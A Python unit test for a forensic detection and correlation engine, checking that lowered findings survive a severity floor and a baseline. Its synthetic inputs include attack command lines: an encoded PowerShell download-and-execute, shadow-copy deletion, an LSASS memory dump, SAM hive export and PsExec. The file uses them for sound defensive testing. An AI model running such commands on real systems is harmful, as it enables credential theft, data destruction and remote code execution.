"""THE INVARIANT: no finding a rule produced is deleted by the severity floor or by a
baseline. A counterweight LOWERS (and stamps `lowered_by`); the floor may drop raw
low-value rows, never a lowered finding.

2026-12-15 review: counterweights set "low" with no stamp, and at a new case's medium
floor they were gone -- a LOLBin beaconing from three hosts, a forged machine-account
ticket, a successful spray -- while process rules and the burst still DELETED baseline
matches. This sweep drives every counterweight branch it can reach in correlate.py and
the rules_*.py modules through the mapper and assemble(min_severity="medium"), and checks:
  1. the floor dropped nothing but the rows that are low by design (named below);
  2. each branch's lowered row is there;
  3. with this very data as the clean baseline, every finding is still there (lowered);
     a burst may dissolve, but each of its detections keeps a row.

Synthetic hosts, users, addresses (TEST-NET) and paths only.
"""
import base64
import os
import sys
import unittest
from unittest import mock

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from _engine import C as correlate  # noqa: E402
from services.fusion import store  # noqa: E402
from services.fusion.mappers import map_agentic  # noqa: E402

T0, T1 = "2026-05-01T08:00:00Z", "2026-05-01T08:30:00Z"
NET, PSL, PST = "Windows.Network.Netstat", "Windows.System.Pslist", "Generic.System.Pstree"
HAY, EVTX = "Windows.Hayabusa.Rules", "DetectRaptor.Windows.Detection.Evtx"
REN, KRB = "DetectRaptor.Windows.Detection.BinaryRename", "Windows.Kerberos.GoldenTicketTriage"
WIN = "Windows.EventLogs.CondensedAccountUsage"
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
WINDOW = {"start": "2026-03-01T00:00:00Z", "end": "2026-06-01T00:00:00Z"}

# Rows a rule rates low on their own -- nothing was lowered -- which the floor drops by
# design: an address several hosts reach that nothing names, failures of one account.
BY_DESIGN = ("contacted from", "Failed logons for '")


def _host(i):
    return {"_client_id": f"C.{i}", "_hostname": f"PC{i}"}


def _proc(pid, name, exe, host=1, ct=T0, **extra):
    return dict({"Pid": pid, "Ppid": 4, "Name": name, "Exe": exe, "CommandLine": exe, "CreateTime": ct},
                **_host(host), **extra)


def _sock(pid, name, raddr, host=1, status="ESTAB", lport=50000, rport=443, laddr="10.0.0.5"):
    return dict({"Pid": pid, "Name": name, "Family": "IPv4", "Type": "TCP", "Status": status,
                 "Laddr.IP": laddr, "Laddr.Port": lport, "Raddr.IP": raddr, "Raddr.Port": rport,
                 "Timestamp": T1}, **_host(host))


def _linux(exe, host):
    return dict({"Pid": 4100, "Ppid": 1, "Name": exe.split("/")[-1], "Exe": exe, "CommandLine": exe,
                 "StartTime": T0}, **_host(host))


def _evtx(rule, ts, cmd, h=40):
    return dict({"EventTime": ts, "Computer": f"PC{h}", "Channel": "Security", "EventID": 4688,
                 "Detection": {"Name": rule}, "EventData": {"NewProcessName": cmd.split(" ")[0], "CommandLine": cmd},
                 "Message": "A new process has been created."}, **_host(h))


def _hay(title, cmd, h, ts, level="medium", rec=1):
    return dict({"Title": title, "Level": level, "Channel": "Sec", "EID": 4688, "Computer": f"PC{h}",
                 "Timestamp": ts, "RecordID": rec, "Details": f"Cmdline: {cmd} ¦ Proc: C:\\x\\a.exe"}, **_host(h))


def _win(user, host, eid, lt, ip="-", ws="-", pkg="NTLM", at="2026-03-02T09:00:00Z", count=1, last=None):
    r = {"UserName": user, "DomainName": "CORP", "IpAddress": ip, "ClientName": ws, "Computer": host,
         "EventID": eid, "LogonType": lt, "AuthenticationPackageName": pkg, "EventTime": at, "Count": count,
         "_hostname": host, "_client_id": f"C.{host}"}
    if last:
        r["LastSeen"] = last
    return r


def _enc(script):
    return base64.b64encode(script.encode("utf-16le")).decode()


# (scenario, collected rows, the lowered row each branch must leave behind)
SCENARIOS = [
    ("M4 servicing copy", {PSL: [_proc(900, "dllhost.exe", r"C:\Windows\WinSxS\amd64_x\dllhost.exe", host=2)]},
     ["running from a Windows servicing folder"]),
    ("M4 nested Windows tree", {PSL: [_proc(901, "svchost.exe",
                                            r"C:\ProgramData\layers\abc\Files\Windows\System32\svchost.exe", host=3)]},
     ["running from a copy of the Windows folder"]),
    ("M5 parent order unknown", {PST: [_proc(600, "winlogon.exe", r"C:\Windows\System32\winlogon.exe", host=4, ct=None),
                                       dict(_proc(700, "cmd.exe", r"C:\Windows\System32\cmd.exe", host=4), Ppid=600)]},
     ["cmd.exe started by winlogon.exe"]),
    ("M7 upgraded binary, AppImage, fleet path", {"Linux.Sys.Pslist": [
        _linux("/usr/sbin/sshd (deleted)", 5), dict(_linux("/home/u/Ed.AppImage", 6), Pid=4000),
        dict(_linux("/tmp/.mount_EdAbc/usr/bin/ed", 6), Ppid=4000)]       # started by its AppImage (round 6)
        + [dict(_linux(f"/tmp/scan_{i}{i}/agent", 7 + i), StartTime=f"2026-03-0{1 + i}T08:00:00Z")
           for i in range(3)]},                                         # on 3 days: one day is a push
     ["Running program's file was replaced on disk", "AppImage running", "Program running from a temporary folder"]),
    ("M8 one program to one address on 3 hosts", {
        PSL: [_proc(4100, "rundll32.exe", r"C:\Windows\System32\rundll32.exe", host=h, ct=f"2026-03-0{h - 10}T08:00:00Z")
              for h in (11, 12, 13)],
        NET: [_sock(4100, "rundll32.exe", "198.51.100.9", host=h) for h in (11, 12, 13)]},
     ["rundll32.exe holds an outbound connection"]),
    ("M10 loopback and fleet listeners", {
        PSL: [_proc(5200, "agent.exe", r"C:\Users\a\AppData\Local\x\agent.exe", host=14)]
        + [_proc(5300, "relay.exe", r"C:\Users\Public\relay.exe", host=h, ct=f"2026-03-0{h - 14}T08:00:00Z")
           for h in (15, 16, 17)],
        NET: [_sock(5200, "agent.exe", "127.0.0.1", host=14, status="LISTEN", lport=4444, rport=0, laddr="127.0.0.1")]
        + [_sock(5300, "relay.exe", "0.0.0.0", host=h, status="LISTEN", lport=8080, rport=0, laddr="0.0.0.0")
           for h in (15, 16, 17)]},
     ["agent.exe (5200)", "relay.exe (5300)"]),
    ("injection in a JIT runtime", {
        PSL: [_proc(2040, "OUTLOOK.EXE", r"C:\Program Files\Office\OUTLOOK.EXE", host=18)],
        "Windows.Detection.Malfind": [dict({"ProcessName": "OUTLOOK.EXE", "Pid": 2040, "Protection": "xrw",
                                            "CreateTime": T0, "YaraHit": [{"Rule": "shellcode_get_eip"}],
                                            "SectionSize": 241664}, **_host(18))],
        NET: [_sock(2040, "OUTLOOK.EXE", "52.97.146.162", host=18)]},
     ["Executable private memory matching a generic rule"]),
    ("Kerberos ticket of a machine account", {KRB: [
        dict({"Client": "WS19$@CORP.LOCAL", "Server": "krbtgt/CORP", "TicketType": "TGT", "LifetimeDays": 0,
              "Flag_EmptyKdcCalled": True, "Suspicious": True}, **_host(19)),
        dict({"Client": "DC20$@CORP.LOCAL", "Server": "krbtgt/CORP", "TicketType": "TGT", "LifetimeDays": 3650,
              "Suspicious": True}, **_host(20))]},
     ["Kerberos ticket with no issuing KDC recorded on PC19", "Kerberos ticket valid for 3650 days on PC20"]),
    ("renamed copies on disk", {REN: [
        dict({"Name": "ab" * 32 + ".exe", "OSPath": "C:\\Backup\\store\\" + "ab" * 32 + ".exe",
              "Hash": {"SHA256": "ab" * 32}, "VersionInformation": {"OriginalFilename": "cmd.exe"},
              "Btime": "2026-03-02T10:00:00Z"}, **_host(21)),
        dict({"Name": "helper.exe", "OSPath": r"C:\Tools\helper.exe", "Hash": {"SHA256": "cd" * 32},
              "VersionInformation": {"OriginalFilename": "procdump.exe"}, "Btime": "2026-03-02T10:00:00Z"}, **_host(22)),
        dict({"Name": "helper.exe", "OSPath": r"C:\Tools\helper.exe", "Hash": {"SHA256": "cd" * 32},
              "VersionInformation": {"OriginalFilename": "procdump.exe"}, "Btime": "2026-03-02T10:00:00Z"}, **_host(23))]},
     ["copied as " + "ab" * 32, "Same file"]),
    ("browser native-messaging helper", {PST: [
        _proc(800, "chrome.exe", r"C:\Program Files\Google\Chrome\Application\chrome.exe", host=24),
        dict(_proc(801, "cmd.exe", r"C:\Windows\System32\cmd.exe", host=24, ct=T1), Ppid=800,
             CommandLine='C:\\Windows\\system32\\cmd.exe /d /s /c ""C:\\Program Files\\Vendor\\host.exe" '
                         'chrome-extension://abcdefghijklmnopabcdefghijklmnop/" < \\\\.\\pipe\\chrome.'
                         'nativeMessaging.in.0a1b > \\\\.\\pipe\\chrome.nativeMessaging.out.0a1b')]},
     ["Browser started an extension's native helper"]),
    ("catalogue lowering", {HAY: [dict({"Title": "Suspicious Service Path", "Level": "high", "Channel": "System",
                                        "EID": 7045, "Computer": "PC25", "Timestamp": T0, "RecordID": 3,
                                        "Details": r"Svc: Print ¦ Path: %SystemRoot%\system32\svchost.exe -k print"},
                                       **_host(25))]},
     ["Lowered by rule shared-service-host"]),
    ("content rules' counterweights", {HAY: [
        _hay("Shadow Copy Deletion", "vssadmin delete shadows /for=C: /oldest /quiet", 26, T0),
        _hay("Suspicious PowerShell", f"{PS} -enc {_enc(chr(35) + ' iex (iwr https://example.org/x)')}", 27, T0)]},
     ["Recovery-inhibiting command", "PowerShell contains download-and-execute text"]),
    ("a burst of detections", {EVTX: [
        _evtx("T1033-Whoami Execution", "2026-03-01T10:00:00Z", r"C:\Windows\System32\whoami.exe /all"),
        _evtx("T1087.002-Domain Group Discovery", "2026-03-01T10:02:00Z",
              r'C:\Windows\System32\net.exe group "domain admins" /domain'),
        _evtx("T1003.001-Lsass Dump", "2026-03-01T10:05:00Z",
              r"C:\Windows\System32\rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 620 C:\Users\Public\l.dmp full"),
        _evtx("T1003.002-Registry Hive Export", "2026-03-01T10:07:00Z",
              r"C:\Windows\System32\reg.exe save HKLM\SAM C:\Users\Public\s.hiv"),
        _evtx("T1569.002-PsExec Service Start", "2026-03-01T10:11:00Z", r"C:\Users\Public\PsExec64.exe \\srv01 -s cmd.exe")]},
     ["Burst of 5 detections", "Credential dumping"]),
]

# rules_identity (owned by the identity batch): the same invariant applies to its counterweights.
IDENTITY = [
    # a relay's proof is its history, never the machine names a client sends (round 6)
    ("spray through a relay", {WIN: [_win(f"u{i}", "DC1", 4625, 3, ip="10.0.0.66", ws=f"WS{i % 3}",
                                          at=f"2026-03-02T09:{i:02d}:00Z") for i in range(6)]
                               + [_win(f"u{i}", "DC1", 4624, 3, ip="10.0.0.66", ws=f"WS{i % 3}",
                                       at=f"2026-02-27T09:{i:02d}:00Z") for i in range(3)]},
     ["Failed logons for 6 accounts from 10.0.0.66"]),
    ("public egress", {WIN: [_win(f"u{i}", "SRV1", 4624, 3, ip="81.2.3.5", ws="GW",
                                  at=f"2026-03-0{2 + i}T09:00:00Z") for i in range(4)]},
     ["Successful network logon from a public address 81.2.3.5"]),
    ("a routine NewCredentials logon", {WIN: [_win("eve", "WS1", 4624, 9, pkg="Negotiate", count=50,
                                                   last="2026-04-02T09:00:00Z")]},
     ["NewCredentials logon (type 9)"]),
]


def _fuse(data, baseline=None):
    dropped = []
    real = correlate._findings_floor

    def spy(g, min_severity, dispositions, below):
        before = list(g.findings)
        real(g, min_severity, dispositions, below)
        kept = {id(f) for f in g.findings}
        dropped.extend(f for f in before if id(f) not in kept)

    ents, rels = map_agentic(store._filter_supported(data), run_id="r1")
    with mock.patch.object(correlate, "_findings_floor", spy):
        g = correlate.assemble("c", [(ents, rels)], ["r1"], min_severity="medium",
                               baseline=baseline, window=WINDOW)
    return g, dropped


class FloorAndBaselineKeepRuleFindings(unittest.TestCase):
    def _sweep(self, scenarios):
        for name, data, expected in scenarios:
            with self.subTest(name):
                g, dropped = _fuse(data)
                self.assertEqual([], [f.title for f in dropped if not any(b in f.title for b in BY_DESIGN)])
                for text in expected:
                    self.assertTrue([f for f in g.findings if text in f.title],
                                    (text, [f.title for f in g.findings]))
                # The same data as this environment's clean baseline: lowered, never deleted.
                g2, dropped2 = _fuse(data, baseline=correlate.baseline_fingerprint(g))
                self.assertEqual([], [f.title for f in dropped2 if not any(b in f.title for b in BY_DESIGN)])
                after = {i for f in g2.findings for i in f.ids() + correlate._part_ids(f)}
                shown = {i for f in g2.findings for i in f.entity_ids or []}
                for f in g.findings:
                    if f.title.startswith("Burst of"):
                        self.assertTrue(set(f.entity_ids) <= shown, f.title)   # each detection keeps a row
                    else:
                        self.assertIn(f.id, after, f.title)

    def test_every_counterweight_in_correlate_and_the_process_and_content_rules(self):
        self._sweep(SCENARIOS)

    # rules_identity's counterweights (batch6-b) stamp lowered_by too; at bc316479 they
    # set "low" with no stamp and the floor deleted them.
    def test_every_identity_counterweight(self):
        self._sweep(IDENTITY)


if __name__ == "__main__":
    unittest.main()
